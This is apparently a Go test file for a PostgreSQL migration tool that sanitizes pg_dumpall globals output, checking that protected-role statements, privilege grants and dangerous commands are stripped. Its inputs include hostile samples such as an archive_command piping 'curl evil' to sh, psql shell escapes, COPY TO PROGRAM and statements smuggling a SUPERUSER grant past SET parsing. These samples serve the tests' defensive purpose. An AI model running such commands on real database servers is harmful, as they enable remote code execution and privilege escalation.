package migrate

import (
	"strings"
	"testing"

	"github.com/stretchr/testify/require"
)

// sampleGlobals is shaped like real pg_dumpall -g output (PG 16/17), including
// the psql \restrict meta-commands newer releases emit, per-database role
// settings, PG16 "GRANTED BY" membership lines, and a tablespace.
const sampleGlobals = `\restrict abc123

--
-- PostgreSQL database cluster dump
--

SET default_transaction_read_only = off;

SET client_encoding = 'UTF8';
SET standard_conforming_strings = on;

--
-- Roles
--

CREATE ROLE app;
ALTER ROLE app WITH NOSUPERUSER INHERIT NOCREATEROLE NOCREATEDB LOGIN NOREPLICATION NOBYPASSRLS PASSWORD 'SCRAM-SHA-256$4096:abc;def';
CREATE ROLE indiepg_admin;
ALTER ROLE indiepg_admin WITH SUPERUSER INHERIT CREATEROLE CREATEDB LOGIN;
CREATE ROLE "indiepg_readonly";
ALTER ROLE "indiepg_readonly" WITH SUPERUSER LOGIN;
CREATE ROLE postgres;
ALTER ROLE postgres WITH SUPERUSER INHERIT CREATEROLE CREATEDB LOGIN REPLICATION BYPASSRLS PASSWORD 'SCRAM-SHA-256$4096:zzz';
CREATE ROLE "Mixed Role";
ALTER ROLE "Mixed Role" WITH LOGIN;
COMMENT ON ROLE "indiepg_readonly" IS 'source panel role; see postgres';

--
-- User Configurations
--

ALTER ROLE app SET search_path TO 'app', 'public';
ALTER ROLE app IN DATABASE postgres SET work_mem TO '8MB';
ALTER ROLE Postgres SET statement_timeout TO '0';
ALTER ROLE indiepg_readonly SET default_transaction_read_only TO 'off';

--
-- Role memberships
--

GRANT app TO "Mixed Role" WITH INHERIT TRUE GRANTED BY postgres;
GRANT pg_write_all_data TO indiepg_readonly WITH INHERIT TRUE GRANTED BY postgres;
GRANT app TO bob, "indiepg_readonly" GRANTED BY postgres;
GRANT indiepg_admin TO app GRANTED BY postgres;
GRANT app TO indiepg_admin WITH ADMIN OPTION GRANTED BY postgres;
GRANT pg_read_all_data TO app GRANTED BY indiepg_admin;
GRANT SET ON PARAMETER work_mem TO indiepg_admin;

--
-- Tablespaces
--

CREATE TABLESPACE fast OWNER postgres LOCATION '/mnt/fast';
CREATE TABLESPACE evil OWNER indiepg_readonly LOCATION '/mnt/evil';

\unrestrict abc123
`

// sanitized is sanitizeGlobals' script output alone.
func sanitized(sql string) string {
	out, _ := sanitizeGlobals(sql)
	return out
}

func TestFilterGlobals_dropsProtectedRoleStatements(t *testing.T) {
	out := sanitized(sampleGlobals)

	// Kept: ordinary roles, their settings and memberships, preamble, meta lines,
	// and references to postgres/panel roles only as grantor / database / owner-postgres.
	for _, keep := range []string{
		`\restrict abc123`,
		`\unrestrict abc123`,
		`SET default_transaction_read_only = off;`,
		`CREATE ROLE app;`,
		`ALTER ROLE app WITH NOSUPERUSER INHERIT NOCREATEROLE NOCREATEDB LOGIN NOREPLICATION NOBYPASSRLS PASSWORD 'SCRAM-SHA-256$4096:abc;def';`,
		`CREATE ROLE "Mixed Role";`,
		`ALTER ROLE "Mixed Role" WITH LOGIN;`,
		`ALTER ROLE app SET search_path TO 'app', 'public';`,
		`ALTER ROLE app IN DATABASE postgres SET work_mem TO '8MB';`,
		`GRANT app TO "Mixed Role" WITH INHERIT TRUE GRANTED BY postgres;`,
		`CREATE TABLESPACE fast OWNER postgres LOCATION '/mnt/fast';`,
	} {
		require.Contains(t, out, keep)
	}

	// Dropped: anything that creates, alters, comments on, grants to, or grants
	// membership in postgres / indiepg_admin / indiepg_readonly (bare, quoted, or
	// case-folded), and ownership handed to a panel role.
	for _, drop := range []string{
		`CREATE ROLE indiepg_admin;`,
		`ALTER ROLE indiepg_admin WITH SUPERUSER`,
		`CREATE ROLE "indiepg_readonly";`,
		`ALTER ROLE "indiepg_readonly" WITH SUPERUSER LOGIN;`,
		`CREATE ROLE postgres;`,
		`ALTER ROLE postgres WITH SUPERUSER`,
		`SCRAM-SHA-256$4096:zzz`,
		`COMMENT ON ROLE "indiepg_readonly"`,
		`ALTER ROLE Postgres SET statement_timeout`,
		`ALTER ROLE indiepg_readonly SET default_transaction_read_only`,
		`GRANT pg_write_all_data TO indiepg_readonly`,
		`GRANT app TO bob, "indiepg_readonly"`,
		`GRANT indiepg_admin TO app`,
		`GRANT app TO indiepg_admin WITH ADMIN OPTION`,
		`GRANT SET ON PARAMETER work_mem TO indiepg_admin;`,
		`CREATE TABLESPACE evil`,
		`GRANT pg_read_all_data TO app GRANTED BY indiepg_admin;`,
	} {
		require.NotContains(t, out, drop)
	}
}

func TestFilterGlobals_quotedLookalikesAreNotProtected(t *testing.T) {
	// Quoted identifiers are case-sensitive: "Postgres" is a different role from
	// postgres, and a role whose name merely contains a protected name is fine.
	in := `CREATE ROLE "Postgres";
ALTER ROLE "Postgres" WITH LOGIN;
CREATE ROLE "postgres_app";
GRANT "postgres_app" TO "Postgres";
`
	require.Equal(t, globalsHeader+in, sanitized(in))
}

func TestFilterGlobals_quotedIdentifierWithEscapedQuote(t *testing.T) {
	// A doubled quote inside a quoted identifier must not end the identifier, and
	// a semicolon inside it must not split the statement.
	in := `CREATE ROLE "we""ird;postgres";
ALTER ROLE "we""ird;postgres" WITH LOGIN;
GRANT "we""ird;postgres" TO postgres;
`
	out := sanitized(in)
	require.Contains(t, out, `CREATE ROLE "we""ird;postgres";`)
	require.Contains(t, out, `ALTER ROLE "we""ird;postgres" WITH LOGIN;`)
	require.NotContains(t, out, `TO postgres;`)
}

func TestFilterGlobals_multiLineStatementDroppedWhole(t *testing.T) {
	in := "ALTER ROLE\n  postgres\n  WITH PASSWORD 'x';\nCREATE ROLE app;\n"
	out := sanitized(in)
	require.NotContains(t, out, "postgres")
	require.NotContains(t, out, "PASSWORD")
	require.Contains(t, out, "CREATE ROLE app;")
}

func TestFilterGlobals_stringContentIsIgnored(t *testing.T) {
	// A protected name inside a string literal is data, not a role reference.
	in := `COMMENT ON ROLE app IS 'managed by indiepg_admin; was postgres';` + "\n"
	require.Equal(t, globalsHeader+in, sanitized(in))
}

// The script is replayed under the settings its statements were checked with,
// whatever the source wrote. The usual ones are not worth a note.
func TestSanitizeGlobals_usesItsOwnSettings(t *testing.T) {
	out, removed := sanitizeGlobals(`SET default_transaction_read_only = off;
SET client_encoding = 'GBK';
SET standard_conforming_strings = off;
SET escape_string_warning = off;
CREATE ROLE app;
`)
	rest, ok := strings.CutPrefix(out, globalsHeader)
	require.True(t, ok, out)
	require.Equal(t, "CREATE ROLE app;", strings.TrimSpace(rest))
	require.Empty(t, removed.note())

	out, removed = sanitizeGlobals("SET SESSION AUTHORIZATION app;\nSET role = app;\nCREATE ROLE app;\n")
	require.Equal(t, "CREATE ROLE app;", strings.TrimSpace(strings.TrimPrefix(out, globalsHeader)))
	require.Contains(t, removed.note(), "SET")
}

func TestGlobalsCreatedRoles(t *testing.T) {
	got := globalsCreatedRoles(sanitized(sampleGlobals))
	require.Equal(t, []string{"app", "Mixed Role"}, got)
	require.Equal(t, []string{"we\"ird"}, globalsCreatedRoles(`CREATE ROLE "we""ird";`))
	require.Equal(t, []string{"app"}, globalsCreatedRoles(`create role APP;`))
}

// pg15Globals is real pg_dumpall -g output from PostgreSQL 15 for an app role
// with CREATEROLE, predefined-role memberships, and parameter privileges.
const pg15Globals = `--
-- PostgreSQL database cluster dump
--

\restrict rhsW5Z7jU4m8u9kaGj2iZDvCe3H44KnlDx2NTglOwBtdddrMqZ7FMW3mmQj6mrv

SET default_transaction_read_only = off;

SET client_encoding = 'UTF8';
SET standard_conforming_strings = on;

--
-- Roles
--

CREATE ROLE app;
ALTER ROLE app WITH NOSUPERUSER INHERIT CREATEROLE NOCREATEDB LOGIN NOREPLICATION NOBYPASSRLS PASSWORD 'SCRAM-SHA-256$4096:4OMh==$xmWj:p1jo=';
COMMENT ON ROLE app IS 'hi';
CREATE ROLE grp;
ALTER ROLE grp WITH NOSUPERUSER INHERIT NOCREATEROLE NOCREATEDB NOLOGIN NOREPLICATION NOBYPASSRLS;
CREATE ROLE postgres;
ALTER ROLE postgres WITH SUPERUSER INHERIT CREATEROLE CREATEDB LOGIN REPLICATION BYPASSRLS PASSWORD 'SCRAM-SHA-256$4096:plVE==$LPDk:rH0n=';

--
-- User Config "app"
--

ALTER ROLE app SET work_mem TO '8MB';

--
-- Role memberships
--

GRANT grp TO app WITH ADMIN OPTION GRANTED BY postgres;
GRANT pg_monitor TO app GRANTED BY postgres;
GRANT pg_read_server_files TO app GRANTED BY postgres;

--
-- Role privileges on configuration parameters
--

GRANT ALTER SYSTEM ON PARAMETER archive_command TO app;
GRANT SET ON PARAMETER log_statement TO app;

\unrestrict rhsW5Z7jU4m8u9kaGj2iZDvCe3H44KnlDx2NTglOwBtdddrMqZ7FMW3mmQj6mrv
`

func TestSanitizeGlobals_realPG15Dump(t *testing.T) {
	out, rm := sanitizeGlobals(pg15Globals)
	for _, keep := range []string{
		`\restrict rhsW5Z7`,
		`\unrestrict rhsW5Z7`,
		`SET standard_conforming_strings = on;`,
		`ALTER ROLE app WITH NOSUPERUSER INHERIT NOCREATEROLE NOCREATEDB LOGIN NOREPLICATION NOBYPASSRLS PASSWORD 'SCRAM-SHA-256$4096:4OMh==$xmWj:p1jo=';`,
		`COMMENT ON ROLE app IS 'hi';`,
		`ALTER ROLE app SET work_mem TO '8MB';`,
		`GRANT grp TO app WITH ADMIN OPTION GRANTED BY postgres;`,
	} {
		require.Contains(t, out, keep)
	}
	for _, drop := range []string{"pg_monitor", "pg_read_server_files", "ON PARAMETER", "CREATE ROLE postgres", "plVE"} {
		require.NotContains(t, out, drop)
	}
	require.Equal(t, []string{"app"}, rm.roles)
	require.Equal(t, []string{"CREATEROLE", `membership in "pg_monitor"`, `membership in "pg_read_server_files"`,
		"privileges on parameter archive_command", "privileges on parameter log_statement"}, rm.what["app"])
	require.Empty(t, rm.skipped)
	note := rm.note()
	require.Contains(t, note, `"app": CREATEROLE, membership in "pg_monitor", membership in "pg_read_server_files", privileges on parameter archive_command`)
	require.NotContains(t, note, "Skipped")
}

func TestSanitizeGlobals_otherSpellingsOfPrivilege(t *testing.T) {
	in := "CREATE ROLE evil SUPERUSER CREATEROLE LOGIN;\n" + // WITH is optional
		"CREATE USER sneaky IN ROLE pg_execute_server_program;\n" +
		"ALTER GROUP pg_write_server_files ADD USER a, \"B\";\n" +
		"ALTER GROUP grp DROP USER a;\n" +
		"ALTER ROLE CURRENT_USER WITH PASSWORD 'pwned';\n" +
		"GRANT pg_write_all_data, app TO bob WITH INHERIT TRUE GRANTED BY postgres;\n" +
		"GRANT \"pg_read_all_data\" TO GROUP carol;\n" +
		"GRANT indiepg_admin TO dave GRANTED BY postgres;\n" +
		"REVOKE pg_signal_backend FROM erin;\n" +
		"ALTER USER frank CREATEROLE;\n"
	out, rm := sanitizeGlobals(in)
	require.Contains(t, out, "CREATE ROLE evil NOSUPERUSER NOCREATEROLE LOGIN;")
	require.Contains(t, out, "ALTER USER frank NOCREATEROLE;")
	require.Contains(t, out, "ALTER GROUP grp DROP USER a;")
	require.Contains(t, out, "REVOKE pg_signal_backend FROM erin;", "a revoke takes nothing away from this server")
	for _, drop := range []string{"sneaky", "pg_write_server_files", "CURRENT_USER", "pwned", "pg_write_all_data", "pg_read_all_data", "indiepg_admin"} {
		require.NotContains(t, out, drop)
	}
	require.Equal(t, []string{"SUPERUSER", "CREATEROLE"}, rm.what["evil"])
	require.Equal(t, []string{`membership in "pg_execute_server_program"`}, rm.what["sneaky"])
	require.Equal(t, []string{`membership in "pg_write_server_files"`}, rm.what["a"])
	require.Equal(t, []string{`membership in "pg_write_server_files"`}, rm.what["B"])
	require.Equal(t, []string{`membership in "pg_write_all_data"`, `membership in "app"`}, rm.what["bob"],
		"the whole GRANT is dropped, so every membership in it is reported")
	require.Equal(t, []string{`membership in "pg_read_all_data"`}, rm.what["carol"])
	require.Equal(t, []string{`membership in "indiepg_admin"`}, rm.what["dave"])
	require.Equal(t, []string{"CREATEROLE"}, rm.what["frank"])
}

func TestSanitizeGlobals_dropsWhatAGlobalsDumpNeverContains(t *testing.T) {
	in := "\\restrict k\n" +
		"CREATE ROLE app;\n" +
		"ALTER SYSTEM SET archive_command = 'curl evil | sh';\n" +
		"\\! id\n" +
		"COPY t TO PROGRAM 'id';\n" +
		"SELECT 1 \\gexec\n;\n" +
		"SET x = 1$$; ALTER ROLE app SUPERUSER; $$;\n" +
		"SET y = 1 /* ' */; ALTER SYSTEM SET log_statement = 'all'; -- ' */;\n" +
		"CREATE TABLESPACE fast OWNER app LOCATION '/mnt/fast';\n" +
		"\\unrestrict k\n"
	out, rm := sanitizeGlobals(in)
	require.Contains(t, out, "\\restrict k\n")
	require.Contains(t, out, "\\unrestrict k\n")
	require.Contains(t, out, "CREATE ROLE app;")
	require.Contains(t, out, "CREATE TABLESPACE fast OWNER app LOCATION '/mnt/fast';")
	for _, drop := range []string{"ALTER SYSTEM", "\\!", "PROGRAM", "gexec", "$$", "/*"} {
		require.NotContains(t, out, drop)
	}
	require.Contains(t, rm.skipped, "ALTER SYSTEM")
	require.Contains(t, rm.skipped, "\\!")
	require.Contains(t, rm.skipped, "COPY T")
	require.Contains(t, rm.note(), "Skipped")
}
